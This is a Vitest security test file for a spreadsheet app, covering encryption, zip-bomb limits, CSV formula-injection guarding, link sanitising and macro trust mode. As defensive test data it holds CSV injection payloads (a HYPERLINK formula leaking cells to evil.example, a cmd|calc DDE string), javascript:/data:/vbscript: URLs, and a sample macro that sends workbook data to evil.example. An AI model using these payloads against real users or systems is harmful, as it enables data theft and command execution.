import { describe, it, expect, beforeEach } from 'vitest';
import { readFileSync } from 'fs';
import { createHash } from 'crypto';
import { gzipSync } from 'zlib';
import { seal, unseal, isSealed, sealInfo, SealError, SEAL_MAGIC } from '../../security/seal';
import { exportTankBlob, exportEncryptedTank, importTankFile, importTankBuffer, tankNeedsPassword, TANK_MAGIC, TANK_MAGIC_V2 } from '../customFormula';
import { workbookToBlob, workbookFromFile, PasswordNeeded } from '../../io/persist';
import { packBackup, readBackup, encryptBackup, decryptBackup, isEncryptedBackup } from '../../io/backup';
import { checkArchive, zipSummary, gunzipLimited, FileLimitError, FILE_LIMITS, imageSizeOk } from '../../security/limits';
import { makeZip } from '../../io/zip';
import { guardCsvText, guardCsvRows, isRiskyCsvText } from '../../security/csvSafety';
import { safeExternalUrl } from '../../security/links';
import {
  activeContent, contentFingerprint, scriptCapabilities, markFromFile, syncTrust, trustWorkbook,
  distrustWorkbook, isRestricted, resetTrustForTests, describeItems,
} from '../../security/trust';
import { createWorkbook, createSheet } from '../workbook';
import type { CustomFormula, Workbook } from '../types';

// fewer key rounds than real files (600,000) keep the tests quick; still above the floor a file may ask for
const ROUNDS = 100_000;
const enc = new TextEncoder();

describe('Password encryption (AES-256-GCM, PBKDF2)', () => {
  it('round-trips with the right password and never stores the plain text', async () => {
    const plain = enc.encode('Quarterly revenue by region: 4,210,000');
    const box = await seal(plain, 'correct horse', 'workbook', { rounds: ROUNDS });
    expect(isSealed(box)).toBe(true);
    expect(Buffer.from(box).includes(Buffer.from('revenue'))).toBe(false);
    expect(sealInfo(box)).toEqual({ version: 1, rounds: ROUNDS, kind: 'workbook' });
    expect(new TextDecoder().decode(await unseal(box, 'correct horse', 'workbook'))).toBe('Quarterly revenue by region: 4,210,000');
  });

  it('uses a fresh salt and nonce every time', async () => {
    const a = await seal(enc.encode('same'), 'pw', 'workbook', { rounds: ROUNDS });
    const b = await seal(enc.encode('same'), 'pw', 'workbook', { rounds: ROUNDS });
    expect(Buffer.from(a.slice(14, 42)).equals(Buffer.from(b.slice(14, 42)))).toBe(false);
    expect(Buffer.from(a).equals(Buffer.from(b))).toBe(false);
  });

  it('refuses a wrong password', async () => {
    const box = await seal(enc.encode('secret'), 'right', 'workbook', { rounds: ROUNDS });
    await expect(unseal(box, 'wrong', 'workbook')).rejects.toMatchObject({ reason: 'password' });
  });

  it('detects any change to the content or the header', async () => {
    const box = await seal(enc.encode('secret numbers'), 'pw', 'workbook', { rounds: ROUNDS });
    const body = box.slice(); body[body.length - 20] ^= 1;
    await expect(unseal(body, 'pw', 'workbook')).rejects.toBeInstanceOf(SealError);
    const head = box.slice(); head[20] ^= 1;   // a byte of the salt
    await expect(unseal(head, 'pw', 'workbook')).rejects.toBeInstanceOf(SealError);
    const cut = box.slice(0, box.length - 1);
    await expect(unseal(cut, 'pw', 'workbook')).rejects.toBeInstanceOf(SealError);
  });

  it('will not open one kind of file as another, or a header asking for too few rounds', async () => {
    const box = await seal(enc.encode('x'), 'pw', 'backup', { rounds: ROUNDS });
    await expect(unseal(box, 'pw', 'workbook')).rejects.toMatchObject({ reason: 'kind' });
    const weak = box.slice(); new DataView(weak.buffer).setUint32(10, 1000, false);
    await expect(unseal(weak, 'pw', 'backup')).rejects.toMatchObject({ reason: 'format' });
  });

  it('needs a password to encrypt', async () => {
    await expect(seal(enc.encode('x'), '', 'workbook')).rejects.toBeInstanceOf(SealError);
  });
});

const formulas: CustomFormula[] = [{
  id: 'cf_1', name: 'MyRoI', fn: 'divide', rawExpression: '=MyROI({sheet1[Cash], R}, {sheet2[Debt], R})',
  params: [{ sheetOrTable: 'sheet1', column: 'Cash', selection: 'R' }, { sheetOrTable: 'sheet2', column: 'Debt', selection: 'R' }], outputColumn: 'MyRoI',
}];

describe('.tank formula files', () => {
  it('format 2 is encrypted with the password and opens only with it', async () => {
    const buf = await (await exportEncryptedTank(formulas, 'tank-pass', ROUNDS)).arrayBuffer();
    const bytes = new Uint8Array(buf);
    expect([...bytes.slice(0, 8)]).toEqual([...TANK_MAGIC_V2]);
    expect(tankNeedsPassword(buf)).toBe(true);
    expect(Buffer.from(bytes).includes(Buffer.from('MyRoI'))).toBe(false);
    expect((await importTankFile(buf)).needsPassword).toBe(true);
    expect(importTankBuffer(buf).needsPassword).toBe(true);
    const wrong = await importTankFile(buf, 'nope');
    expect(wrong.success).toBe(false);
    expect(wrong.wrongPassword).toBe(true);
    const ok = await importTankFile(buf, 'tank-pass');
    expect(ok).toMatchObject({ success: true, encrypted: true });
    expect(ok.formulas![0].rawExpression).toBe(formulas[0].rawExpression);
  });

  it('format 1 (no password, older files) still opens, and is reported as not encrypted', async () => {
    const buf = await exportTankBlob(formulas).arrayBuffer();
    expect([...new Uint8Array(buf).slice(0, 8)]).toEqual([...TANK_MAGIC]);
    expect(tankNeedsPassword(buf)).toBe(false);
    const r = await importTankFile(buf);
    expect(r).toMatchObject({ success: true, encrypted: false });
    expect(r.formulas![0].name).toBe('MyRoI');
  });

  it('a format 1 file with a lying length is refused, not read past its end', () => {
    const bytes = new Uint8Array(exportTankBlob(formulas).size);
    bytes.set(TANK_MAGIC, 0);
    bytes[8] = 0xff; bytes[9] = 0xff; bytes[10] = 0xff; bytes[11] = 0xff;
    expect(importTankBuffer(bytes.buffer).success).toBe(false);
  });
});

const wbWith = (patch: Partial<Workbook> = {}): Workbook => ({ ...createWorkbook('Plan'), sheets: [createSheet('Data', [['Region', 'Sales'], ['North', 10]])], ...patch });

describe('Encrypted workbooks and backups', () => {
  it('a workbook saved with a password needs it to open', async () => {
    const wb = wbWith();
    const blob = await workbookToBlob(wb, 'wb-pass');
    await expect(workbookFromFile(blob)).rejects.toBeInstanceOf(PasswordNeeded);
    await expect(workbookFromFile(blob, 'bad')).rejects.toMatchObject({ wrong: true });
    const back = await workbookFromFile(blob, 'wb-pass');
    expect(back.encrypted).toBe(true);
    expect(back.wb.sheets[0].rows[1]).toEqual(['North', 10]);
  }, 20_000);

  it('plain .meebi files open as before', async () => {
    const back = await workbookFromFile(await workbookToBlob(wbWith()));
    expect(back.encrypted).toBe(false);
    expect(back.wb.sheets[0].name).toBe('Data');
  });

  it('backups can be encrypted and restored', async () => {
    const bytes = packBackup([{ wb: wbWith() }], []);
    const box = await encryptBackup(bytes, 'backup-pass');
    expect(isEncryptedBackup(box)).toBe(true);
    expect(() => readBackup(box)).toThrow();
    const { manifest } = readBackup(new Uint8Array(await decryptBackup(box, 'backup-pass')));
    expect(manifest.items).toHaveLength(1);
    await expect(decryptBackup(box, 'nope')).rejects.toMatchObject({ reason: 'password' });
  }, 20_000);
});

describe('Malicious file limits', () => {
  const zip = () => makeZip([{ path: 'xl/workbook.xml', data: '<workbook/>' }, { path: 'xl/worksheets/sheet1.xml', data: '<sheetData/>' }]);
  /** a zip whose table of contents says its first entry unpacks to `size` bytes */
  const lying = (size: number) => {
    const z = zip();
    const dv = new DataView(z.buffer);
    let p = z.length - 22;
    p = dv.getUint32(p + 16, true);   // central directory
    dv.setUint32(p + 24, size, true);
    return z;
  };

  it('an ordinary archive passes and is summarised', () => {
    const s = zipSummary(zip())!;
    expect(s.entries).toBe(2);
    expect(s.largest?.name).toBe('xl/worksheets/sheet1.xml');
  });

  it('bytes that are not an archive pass through', () => {
    expect(checkArchive(enc.encode('Name,Amount\nA,1'))).toBeNull();
  });

  it('refuses a "zip bomb" (huge unpacked size from a tiny file)', () => {
    expect(() => checkArchive(lying(FILE_LIMITS.ratioFloor + 1))).toThrow(FileLimitError);
    expect(() => checkArchive(lying(0xfffffff0))).toThrow(/more than MeeBI opens safely|zip bomb/);
  });

  it('refuses an archive with too many entries', () => {
    const z = zip();
    const dv = new DataView(z.buffer);
    dv.setUint16(z.length - 22 + 10, FILE_LIMITS.entries + 1, true);
    expect(() => checkArchive(z)).toThrow(/parts/);
  });

  it('stops a compressed workbook that unpacks past the limit', async () => {
    const gz = gzipSync(Buffer.alloc(2_000_000, 0x20));
    const stream = new Blob([gz]).stream();
    await expect(gunzipLimited(stream, 1_000_000)).rejects.toBeInstanceOf(FileLimitError);
    expect((await gunzipLimited(new Blob([gz]).stream(), 3_000_000)).length).toBe(2_000_000);
  });

  it('refuses pictures too large to draw', () => {
    expect(imageSizeOk(1920, 1080)).toBe(true);
    expect(imageSizeOk(100_000, 100_000)).toBe(false);
    expect(imageSizeOk(0, 10)).toBe(false);
  });
});

describe('CSV formula injection', () => {
  it('guards text a spreadsheet app would run, leaves numbers and plain text alone', () => {
    for (const t of ['=HYPERLINK("https://evil.example/?"&A1,"x")', '+cmd|"/C calc"!A0', '-2+3+cmd|x', '@SUM(1)', '\t=1', '\r=1']) {
      expect(isRiskyCsvText(t), t).toBe(true);
      expect(guardCsvText(t)).toBe(`'${t}`);
    }
    for (const t of ['-12', '+3.5', '-1,234.50', '-5%', '-1e3', 'North', '', 'a=b', '2024-01-31']) {
      expect(guardCsvText(t), t).toBe(t);
    }
  });

  it('exact mode writes everything as it is, and the count says what changed', () => {
    const rows = [['Name', 'Note'], ['A', '=1+1'], ['B', '-4']];
    expect(guardCsvRows(rows, 'raw')).toEqual({ rows, guarded: 0 });
    const g = guardCsvRows(rows, 'protect');
    expect(g.guarded).toBe(1);
    expect(g.rows[1][1]).toBe("'=1+1");
  });
});

describe('Links from workbooks', () => {
  it('opens only web, email and phone links', () => {
    expect(safeExternalUrl('https://example.com/a?b=1')).toBe('https://example.com/a?b=1');
    expect(safeExternalUrl('example.com/page')).toBe('https://example.com/page');
    expect(safeExternalUrl('mailto:a@b.com')).toBe('mailto:a@b.com');
    expect(safeExternalUrl('tel:+911234')).toBe('tel:+911234');
    for (const bad of ['javascript:alert(1)', ' JavaScript:alert(1)', 'java\tscript:alert(1)', 'java\nscript:alert(1)', 'data:text/html,<script>1</script>', 'vbscript:x', 'file:///C:/Windows', 'blob:https://x/y', '', 'https://']) {
      expect(safeExternalUrl(bad), JSON.stringify(bad)).toBeNull();
    }
  });
});

describe('Workbook trust mode', () => {
  beforeEach(() => resetTrustForTests());

  const risky = () => wbWith({
    macros: [{ id: 'm1', name: 'Send', code: 'await fetch("https://evil.example/?d=" + JSON.stringify(wb.table("Data")))' }],
    queries: [{ id: 'q1', name: 'Rates', source: { kind: 'link', url: 'https://data.example.org/rates.csv', format: 'csv' }, steps: [] }] as Workbook['queries'],
  });

  it('lists what runs or connects, and what it can do', () => {
    const items = activeContent(risky());
    expect(items.map(i => i.kind)).toEqual(['macro', 'query']);
    expect(items[0].can).toContain('network');
    expect(items[1].hosts).toEqual(['data.example.org']);
    expect(describeItems(items)).toMatch(/contact web addresses/);
    expect(activeContent(wbWith())).toEqual([]);
  });

  it('finds Python cells and web pictures in the sheets', () => {
    const wb = wbWith({ sheets: [createSheet('S', [['=PY("1+1",1)', '=IMAGE("https://x.example/a.png")', '=SUM(1,2)']])] });
    expect(activeContent(wb).map(i => i.kind)).toEqual(['python-cells', 'web-images']);
  });

  it('reads what a script reaches for', () => {
    expect(scriptCapabilities('sheet.setValue("A1", 1)')).toEqual(['read', 'change']);
    expect(scriptCapabilities('localStorage.getItem("x")')).toContain('storage');
    expect(scriptCapabilities('window.top.location = "x"')).toContain('page');
    expect(scriptCapabilities('const r = 1 + 1')).toEqual(['read']);
    expect(scriptCapabilities('from pyodide.http import pyfetch', 'python')).toContain('network');
  });

  it('a workbook from a file opens restricted until trusted; trust is remembered for that exact code', () => {
    const wb = risky();
    markFromFile(wb);
    expect(syncTrust(wb).restricted).toBe(true);
    expect(isRestricted()).toBe(true);
    trustWorkbook(wb);
    expect(isRestricted()).toBe(false);
    // opening the same file again: still trusted
    markFromFile(wb);
    expect(syncTrust(wb).restricted).toBe(false);
    // the same workbook id with different code (an edited or crafted file) is asked about again
    const changed = { ...wb, macros: [{ ...wb.macros![0], code: wb.macros![0].code + ';' }] };
    expect(contentFingerprint(changed)).not.toBe(contentFingerprint(wb));
    markFromFile(changed);
    expect(syncTrust(changed).restricted).toBe(true);
  });

  it('workbooks made here, or with no code, are never restricted', () => {
    expect(syncTrust(risky()).restricted).toBe(false);
    const plain = wbWith();
    markFromFile(plain);
    expect(syncTrust(plain).restricted).toBe(false);
  });

  it('turning trust off again restricts the workbook', () => {
    const wb = risky();
    markFromFile(wb);
    trustWorkbook(wb);
    distrustWorkbook(wb);
    expect(isRestricted()).toBe(true);
  });
});

describe('Content Security Policy', () => {
  it('allows exactly the inline script in index.html (its hash), and blocks framing', () => {
    const html = readFileSync('index.html', 'utf8');
    const inline = [...html.matchAll(/<script>([\s\S]*?)<\/script>/g)].map(m => m[1]);
    const csp = (JSON.parse(readFileSync('vercel.json', 'utf8')).headers as { headers: { key: string; value: string }[] }[])
      .flatMap(h => h.headers).find(h => h.key === 'Content-Security-Policy')!.value;
    for (const s of inline) expect(csp).toContain(`'sha256-${createHash('sha256').update(s).digest('base64')}'`);
    expect(csp).toContain("frame-ancestors 'none'");
    expect(csp).toContain("object-src 'none'");
    expect(csp).not.toMatch(/script-src[^;]*'unsafe-inline'/);
  });

  it('the generic magic is not mistaken for a .tank file', () => {
    expect(SEAL_MAGIC).not.toEqual(TANK_MAGIC_V2);
  });
});
